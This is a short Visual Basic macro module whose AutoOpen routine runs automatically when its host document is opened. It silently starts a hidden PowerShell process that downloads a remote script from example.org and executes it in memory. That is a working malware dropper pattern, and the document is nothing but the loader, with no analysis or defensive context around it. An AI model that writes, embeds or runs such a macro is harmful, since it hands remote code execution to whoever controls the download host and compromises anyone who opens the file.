Attribute VB_Name = "Module1"
Sub AutoOpen()
    Dim o As Object
    Set o = CreateObject("WScript.Shell")
    o.Run "cmd.exe /c powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://example.org/a.ps1')", 0, False
End Sub
